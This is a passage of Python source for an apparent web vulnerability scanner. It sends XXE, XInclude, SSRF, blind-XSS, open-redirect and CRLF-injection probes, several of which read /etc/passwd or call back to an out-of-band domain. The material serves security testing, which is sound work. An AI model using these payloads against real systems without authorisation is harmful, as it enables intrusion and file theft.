    inside an internal subset, the end of the DOCTYPE). (0, False, 0) if there is none: a document may have only one."""
    pos = 0
    while m := _XML_MISC.match(xml, pos, _DTD_MAX):
        pos = m.end()
    if not xml.startswith("<!DOCTYPE", pos):
        return 0, False, 0
    subset, closed = 0, False
    for m in _DTD_TOKEN.finditer(xml, pos + 9, _DTD_MAX):
        if m[0] == "[" and not subset:
            subset = m.end()
        elif m[0] == "]":
            closed = True
        elif m[0] == ">" and (closed or not subset):
            return subset or m.start(), bool(subset), m.end()
    return 0, False, 0


# The text of an element, or a whole CDATA section (one that is never closed takes the rest of the body: linear)
_XML_TEXT = re.compile(r">(\s*[^<>\s][^<>]*)(?=<)|(<!\[CDATA\[(?:.*?\]\]>|.*\Z))", re.S)
XML_MAX_NODES = 6             # elements of one XML body tried for XXE (two requests each)


async def check_xml(c: Ctx, ip: InsertionPoint) -> None:
    """XXE on XML bodies (ip.kind == 'xml')."""
    body = c.base.body.decode("utf-8", "replace")
    decl = re.match(r"\ufeff?\s*(?:<\?xml[^>]*\?>)?", body)       # a byte order mark stays in front of everything
    prolog, rest = body[:decl.end()], body[decl.end():]
    at, subset, end = _doctype(rest)
    nodes = [m.span(m.lastindex) for m in _XML_TEXT.finditer(rest, end)
             if m[1] or m[2].endswith("]]>") and m[2][9:-3].strip()]
    if not nodes:
        c.log(f"no element with text in the XML body, it is not tested for XXE: {c.base.url}")
    if len(nodes) > XML_MAX_NODES:
        c.log(f"only {XML_MAX_NODES} of {len(nodes)} XML elements with text are tested for XXE (at most {XML_MAX_NODES} per "
              f"request): {c.base.url}")
        nodes = nodes[:XML_MAX_NODES]
    dom = c.oast_new("xxe (body)")
    for start, stop in nodes:
        for system, kind in (("file:///etc/passwd", "file"),) + (((f"http://{dom}/", "oast"),) if dom else ()):
            entity = f'<!ENTITY bwx SYSTEM "{system}">'
            entity = entity if subset else f" [{entity}]" if end else f"<!DOCTYPE bw [{entity}]>"
            doc = prolog + rest[:at] + entity + rest[at:start] + "&bwx;" + rest[stop:]
            r = await c.attack(ip, doc, raw=True)
            if kind == "file":
                hit = _file_hit(r.text, PASSWD)
                if hit:
                    c.report("xxe", ip, doc[:300], f"external entity read /etc/passwd: {_snippet(*hit, 40)}", r, "firm")
                    return


async def check_xinclude(c: Ctx, ip: InsertionPoint) -> None:
    p = '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>'
    r = await c.attack(ip, p)
    hit = _file_hit(r.text, PASSWD)
    if hit and not _file_hit(c.baseline.text, PASSWD):
        c.report("xinclude", ip, p, f"XInclude read /etc/passwd: {_snippet(*hit, 40)}", r, "firm")


async def check_ssrf(c: Ctx, ip: InsertionPoint) -> None:
    urlish = ip.kind == "header" or URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//", ip.value)
    if not urlish:
        return
    dom = c.oast_new(f"ssrf {ip.label}")
    if dom:
        await c.attack(ip, f"http://{dom}/")
        if ip.kind != "header":
            await c.attack(ip, dom)


async def check_bxss(c: Ctx, ip: InsertionPoint) -> None:
    """Blind / stored XSS: the payload may only run later, in someone else's browser
    (an admin panel, a log viewer). Each payload loads a resource from a unique OAST
    domain; an interaction at the end of the scan is the proof (Burp: stored/blind XSS
    via Collaborator)."""
    if ip.kind == "path":
        return
    dom = c.oast_new(f"bxss {ip.label}")
    if not dom:
        return
    # One request carrying both tags: a stored value is often overwritten by the next
    # probe (last write wins), and a <script> added via innerHTML never loads, so the
    # <img> must travel in the same payload.
    # Protocol-relative URLs: no ':' in the payload, which is a common separator inside
    # values (``user:token`` cookies) and would split the payload apart.
    await c.attack(ip, f"'\"><img src=//{dom}/i><script src=//{dom}/s></script>")


async def check_redirect(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind == "header":
        return
    if not (URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//|^/", ip.value)):
        return
    for p in ("https://bw-redirect.example/", "//bw-redirect.example/", "/\\bw-redirect.example/"):
        r = await c.attack(ip, p)
        loc = r.header("location")
        if r.status and 300 <= r.status < 400 and re.match(r"(?i)^(https?:)?[/\\]{2}bw-redirect\.example", loc):
            c.report("open-redirect-active", ip, p, f"Location: {loc}", r, "firm")
            return


async def check_crlf(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind in ("header", "xml"):
        return
    name = "X-Bw-" + _rand(5)
    # JSON, multipart and nested values are not URL-decoded by the server: real line breaks, encoded as the place needs
    # (a cookie value that is only split at ":" or "|" has no such encoding: the percent forms, as for a whole cookie)
    plain = ip.kind in ("json", "multipart") or any(ip.kind != "cookie" or step[0] != "split" for step in ip.layers)
    for p in ((f"\r\n{name}: injected", f"\n{name}: injected") if plain else
              (f"%0d%0a{name}:%20injected", f"%0a{name}:%20injected", f"%E5%98%8A%E5%98%8D{name}:%20injected")):
        r = await c.attack(ip, ip.value + p if plain else _enc(ip.value) + p, raw=not plain)
        # the name is random, so a header of that name proves the split; after the value comes the rest of the line it was in
        if r.header(name).startswith("injected"):
            c.report("crlf", ip, ip.value + p, f"response header injected: {name}: injected", r, "firm")
            return


CHECK_FUNCS = {
    "sqli": check_sqli, "xss": check_xss, "ssti": check_ssti, "cmdi": check_cmdi,
    "nosqli": check_nosqli, "ldapi": check_ldapi, "xpathi": check_xpathi, "csti": check_csti,   # "sspp" runs serially, see scan_request
    "traversal": check_traversal, "ssrf": check_ssrf, "bxss": check_bxss, "redirect": check_redirect, "crlf": check_crlf,
}


# -- the scan job ---------------------------------------------------------------------------
_STOP = (agentpolicy.BudgetExceeded, httpsend.SendCancelled)       # nothing more may be sent: these end the scan


async def _guarded(job: dict, what: str, check, *args) -> None:
    """Run one check. An error in it is logged and the scan goes on with the next check: the pages are the target's,
    and one that breaks a check must not hide the point from the others."""
    try:
        await check(*args)
    except _STOP:
        raise
    except Exception as exc:  # noqa: BLE001
        job["log"].append(f"{what}: {type(exc).__name__}: {exc}")


_LIMITED = (429, 503)          # the target's rate limit or an overload: the payload was not judged


def count_lost(send, job: dict, tally: Counter, normal: Callable[[], Optional[int]]):
    """``send`` that counts the requests which say nothing about their payload, in ``tally`` and ``job``: ``no_answer``
    and ``limited`` (429 / 503, unless ``normal()``, the status of the baseline, is the same)."""
    from blackwall import config

    async def counted(*args, **kwargs) -> Resp:
        r = await send(*args, **kwargs)
        if r.error in (CANCELLED, config.BLOCKED_REASON):
            return r
        tally["sent"] += 1
        lost = "no_answer" if r.error else "limited" if r.status in _LIMITED and r.status != normal() else ""
        if lost:
            tally[lost] += 1
            job[lost] = job.get(lost, 0) + 1
        return r
    return counted


def lost_text(tally: Counter) -> str:
    """The log text for what ``count_lost`` counted ("" if nothing was lost)."""
    parts = [f"{tally[k]} {text}" for k, text in (("no_answer", "got no answer"), ("limited", "were answered 429 / 503"))
             if tally[k]]
    return f"of {tally['sent']} requests {' and '.join(parts)}: what they tested is not known" if parts else ""


async def _still_answers(job: dict, base: Base, send, tally: Counter, normal: Optional[int]) -> None:
    """Say it when requests were lost, and whether the target still answers: a scan of a dead or blocking target must
    not look like a clean one. Costs one request, only after a loss."""
    if text := lost_text(tally):
        job["log"].append(f"{text}: {base.url}")
        if job["state"] == "running" and normal not in _LIMITED:       # else it was said at the start
            r = await send(base.url, base.headers, base.body)
            if r.error != CANCELLED and (r.error or r.status in _LIMITED):
                _not_fully_tested(job, base, f"at the end the unchanged request got {r.error or r.status}")


def _not_fully_tested(job: dict, base: Base, why: str) -> None:
    job["not_fully_tested"] = job.get("not_fully_tested", 0) + 1
    job["log"].append(f"NOT FULLY TESTED: {base.url}: {why}")


async def scan_request(job: dict, base: Base, send, report, oast_new) -> None:
    """Scan one base request: baseline, every insertion point through the checks in
    parallel, then the time-based checks one request at a time."""
    plain_send, tally = send, Counter()
    b1 = await send(base.url, base.headers, base.body)
    if b1.error:
        job["log"].append(f"baseline failed for {base.url}: {b1.error}")
        if b1.error != CANCELLED:
            job["not_fully_tested"] = job.get("not_fully_tested", 0) + 1
        return
    if b1.status in _LIMITED:
        _not_fully_tested(job, base, f"the unchanged request is answered {b1.status} (rate limit or overload)")
    send = count_lost(plain_send, job, tally, lambda: b1.status)
    b2 = await send(base.url, base.headers, base.body)
    found: set[tuple[str, str]] = set()
    proven: set[tuple[str, str]] = set()           # without the candidates: those still need the time-based check

    def report_hit(itype, ip, payload, evidence, r, confidence="firm"):
        found.add((ip.label, itype))
        if confidence != "tentative":
            proven.add((ip.label, itype))
        report(itype, ip, payload, evidence, r, confidence)

    ctx = Ctx(base=base, send=send, report=report_hit, oast_new=oast_new, baseline=b1, baseline2=b2,
              stable=similar(b1, b2), sleep_s=job["sleep_s"], time_checks=job["time_checks"],
              render=_make_renderer(job), log=job["log"].append, found=found)
    if not ctx.stable:
        job["log"].append(f"unstable response (boolean checks skipped): {base.url}")
    points = insertion_points(base, tuple(job["insertion_points"]), job.get("headers") or ())
    if base.body and "body" in job["insertion_points"] and not any(
            p.kind in ("body", "json", "multipart", "xml") for p in points):
        job["log"].append(f"no field found in the request body ({base.ctype or 'no Content-Type'}), it is not tested: "
                          f"{base.url}")
    nested = sum(1 for p in points if p.kind == "json" and p.path and not p.layers)
    if "body" in job["insertion_points"] and not job.get("points") and _json_body(base.ctype, base.body) \
            and (total := _json_nested_total(base.body)) > nested:
        job["log"].append(f"only {nested} of {total} nested JSON values are tested (at most {JSON_MAX_POINTS} per request, "
                          f"{JSON_MAX_DEPTH} levels deep): {base.url}")
    if job.get("points"):
        # Burp "Scan selected insertion point": only the chosen points (by label). Probing
        # neighbouring points too can overwrite a stored value before it is rendered.
        wanted = set(job["points"])
        points = [p for p in points if p.label in wanted]
        if not points:
            job["log"].append(f"none of the selected insertion points exist in {base.url}")
    if any(p.kind == "xml" for p in points) and set(job["checks"]) - {"xxe", "sspp"}:
        job["log"].append(("XML body: the built-in checks test it for XXE only" if "xxe" in job["checks"] else
                           "XML body: not tested by the built-in checks (they test it for XXE only, and that is not "
                           "selected)") + f": {base.url}")
    job["points_total"] += len(points)
    checks = sorted(job["checks"], key=lambda n: n not in ("ldapi", "xpathi"))       # first: see _sqli_quote_parity
    sem = asyncio.Semaphore(job["concurrency"])

    async def one(ip: InsertionPoint) -> None:
        async with sem:
            if job["state"] != "running":
                return
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label}"
            if ip.kind == "xml":
                if "xxe" in job["checks"]:
                    await _guarded(job, f"{ip.label} (xxe)", check_xml, ctx, ip)
            else:
                for name in checks:
                    if job["state"] != "running":
                        return
                    if name == "xxe":
                        if ip.kind not in ("header", "cookie"):
                            await _guarded(job, f"{ip.label} (xxe)", check_xinclude, ctx, ip)
                        continue
                    if name == "sspp" or (name == "traversal" and ip.kind == "header"):
                        continue
                    await _guarded(job, f"{ip.label} ({name})", CHECK_FUNCS[name], ctx, ip)
            await _run_plugins(job, ctx, ip, report_hit)
            if job["state"] == "running":          # a point cut off by a cancel was not tested
                job["points_done"] += 1

    # every point is waited for, so that nothing is still sending when an error ends the scan
    for res in await asyncio.gather(*(one(ip) for ip in points), return_exceptions=True):
        if isinstance(res, BaseException):
            raise res
    await _scan_sspp(job, ctx, points)
    await _scan_timing(job, ctx, [ip for ip in points if ip.kind != "xml"], proven)
    await _still_answers(job, base, plain_send, tally, b1.status)


async def _scan_sspp(job: dict, ctx: Ctx, points: list[InsertionPoint]) -> None:
    """Prototype pollution changes server state: once per JSON request, serially, after the rest."""
    ip = next((p for p in points if p.kind == "json" and not p.layers), None)
    if "sspp" not in job["checks"] or ip is None or job["state"] != "running":
        return
    job["current"] = f"{ctx.base.method} {urlsplit(ctx.base.url).path} · server-side prototype pollution"
    await _guarded(job, "sspp", check_sspp, ctx, ip)


async def _scan_timing(job: dict, ctx: Ctx, points: list[InsertionPoint], proven: set) -> None:
    """Time-based checks, serially, with nothing else of this scan on the wire. Not for what is ``proven`` already."""
    names = [n for n in TIME_CHECK_FUNCS if n in job["checks"]]
    if not (ctx.time_checks and names and points) or job["state"] != "running":
        return
    base = ctx.base
    job["current"] = f"{base.method} {urlsplit(base.url).path} · timing baseline"
    samples = []
    for _ in range(TIMING_SAMPLES):
        r = await ctx.send(base.url, base.headers, base.body)
        if r.error:
            job["log"].append(f"timing baseline failed for {base.url}: {r.error} (time-based checks skipped)")
            job["timing_skipped"] = job.get("timing_skipped", 0) + len(points)
            return
        samples.append(r.elapsed)
    if timing_too_noisy(samples, ctx.sleep_s):
        job["log"].append(f"latency too noisy for time-based checks on {base.url}: "
                          f"spread {max(samples) - min(samples):.2f}s over {TIMING_SAMPLES} samples (skipped)")
        job["timing_skipped"] = job.get("timing_skipped", 0) + len(points)
        return
    ctx.timing_base = statistics.median(samples)
    for ip in points:
        for name in names:
            if job["state"] != "running":
                return
            if (ip.label, name) in proven:
                continue
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label} · {name} timing"
            await _guarded(job, f"{ip.label} ({name} timing)", TIME_CHECK_FUNCS[name], ctx, ip)


class _PluginPoint:
    """plugin_api.ScanPoint for one insertion point (see plugin_api.py)."""

    def __init__(self, ctx: "Ctx", ip: InsertionPoint, plugin, report) -> None:
        self._ctx, self._ip, self._plugin, self._report = ctx, ip, plugin, report
        self.kind, self.name, self.value = ip.kind, ip.name, ip.value
        self.url = ctx.base.url
        self.baseline = ctx.baseline

    async def send(self, value: str, raw: bool = False) -> Resp:
        return await self._ctx.attack(self._ip, value, raw)

    def report(self, issue, resp: Optional[Resp] = None) -> None:
        from blackwall import plugins
        t = plugins.register_issue_type(self._plugin, issue)
        self._report(t, self._ip, issue.detail or "", issue.evidence or "", resp, issue.confidence or "firm")


async def _run_plugins(job: dict, ctx: "Ctx", ip: InsertionPoint, report) -> None:
    from blackwall import plugins
    for p in plugins.active_plugins():
        if job["state"] != "running":
            return
        try:
            await p.active_check(_PluginPoint(ctx, ip, p, report))
        except _STOP:
            raise
        except plugins.ERRORS as exc:       # a plugin must not stop the scan
            plugins._fail(p, "active_check", exc)
        plugins._flush_logs(p)


_KEY_MAX_NAMES = 200           # JSON key paths of one body that go into its request key


def _json_names(node: Any, path: str, depth: int, out: set[str]) -> None:
    """Key paths of a JSON document. List positions are left out and ids or numbers inside a key are masked, so an
    object keyed by id is one shape, not one per id."""
    if isinstance(node, dict):
        items = [(f"{path}.{mask_dynamic(k)}", v) for k, v in node.items()]
    else:
        items = [(path + "[]", v) for v in node] if isinstance(node, list) else []
    for name, v in items:
        if len(out) >= _KEY_MAX_NAMES or depth > JSON_MAX_DEPTH:
            return
        out.add(name)
        _json_names(v, name, depth + 1, out)


_GQL_LITERAL = re.compile(r'"(?:\\.|[^"\\])*(?:"|\\?\Z)|(?<![\w$])-?\d[\d.]*', re.S)
_GQL_DOCUMENT = re.compile(r"\s*(?:(?:query|mutation|subscription|fragment)\b|\{)")


def _gql_document(text: Any) -> str:
    """A digest of a GraphQL document without its literals, comments and spacing; "" for any other text (the words of a
    search form are often called "query" too)."""
    if not isinstance(text, str) or "{" not in text:
        return ""
    plain = re.sub(r"#[^\n]*", " ", _GQL_LITERAL.sub("0", text))
    if not _GQL_DOCUMENT.match(plain):
        return ""
    return hashlib.sha256(" ".join(re.sub(r"[\s,]+|([{}():])", r" \1 ", plain).split()).encode("utf-8", "replace")).hexdigest()[:16]


def _operation(data: Any) -> str:
    """Which operation a GraphQL or JSON-RPC message asks for ("" for anything else): on one URL, with the same member
    names, two operations are two endpoints."""
    if isinstance(data, list):
        return ",".join(sorted({op for x in data if isinstance(x, dict) and (op := _operation(x))}))
    if not isinstance(data, dict):
        return ""
    ext, params = data.get("extensions"), data.get("params")
    if isinstance(ext, str):            # in a URL it is JSON text
        try:
            ext = json.loads(ext)
        except (ValueError, RecursionError):
            ext = None
    stored = ext.get("persistedQuery") if isinstance(ext, dict) else None
    ids = [stored.get("sha256Hash") if isinstance(stored, dict) else None,
           *(data.get(k) for k in ("operationName", "doc_id", "documentId", "queryId"))]
    # a stored query's hash is sent alone or next to the document: the document is enough then
    parts = [doc, str(ids[1] or "")] if (doc := _gql_document(data.get("query"))) else \
        [str(x) for x in ids if isinstance(x, (str, int)) and x] if "variables" in data or ids[0] or ids[1] else []
    if not parts and isinstance(data.get("method"), str) and ("jsonrpc" in data or "params" in data):
        parts = [data["method"]]
        if data["method"] in ("tools/call", "prompts/get") and isinstance(params, dict):      # MCP
            parts.append(str(params.get("name")))
    return "/".join(parts)


def _request_operation(sp, body: bytes, ctype: str) -> str:
    """``_operation`` of a request: from its JSON, GraphQL or form body, else from its query string (GraphQL over GET)."""
    if body and "application/graphql" in ctype and "json" not in ctype:
        return _gql_document(body.decode("utf-8", "replace"))
    try:
        if body and _json_body(ctype, body):
            data = json.loads(body)
        elif body and "multipart/form-data" in ctype:      # GraphQL file upload
            data = json.loads(next((body[a:b] for n, _f, a, b in _multipart_parts(body) if n == "operations"), b"0"))
        elif body and "x-www-form-urlencoded" in ctype:
            data = dict(parse_qsl(body.decode("utf-8", "replace")))
        else:
            data = None
        op = _operation(data)
    except (ValueError, RecursionError):
        op = ""
    return op or _operation(dict(parse_qsl(sp.query)))


def request_key(method: str, url: str, body: bytes, ctype: str) -> str:
    """Same endpoint (scheme, host, port, path) + same parameter names + same GraphQL / JSON-RPC operation = same scan
    target."""
    sp = urlsplit(url)
    names = sorted(k for k, _ in parse_qsl(sp.query, keep_blank_values=True))
    op = _request_operation(sp, body, ctype)
    fields: list[str] = []
    if body and _json_body(ctype, body):
        found: set[str] = set()
        try:
            _json_names(json.loads(body), "", 0, found)
        except (ValueError, RecursionError):
            pass
        fields = sorted(found)
    elif body and "multipart/form-data" in ctype:
        fields = sorted(p[0] for p in _multipart_parts(body))
    elif body and "x-www-form-urlencoded" in ctype:
        fields = sorted(k for k, _ in parse_qsl(body.decode("utf-8", "replace"), keep_blank_values=True))
    host = sp.netloc.rpartition("@")[2].lower().removesuffix({"http": ":80", "https": ":443"}.get(sp.scheme, "\0"))
    return f"{method.upper()} {sp.scheme}://{host}{sp.path}?{'&'.join(names)} {'&'.join(fields)}" + (f" {op}" if op else "")
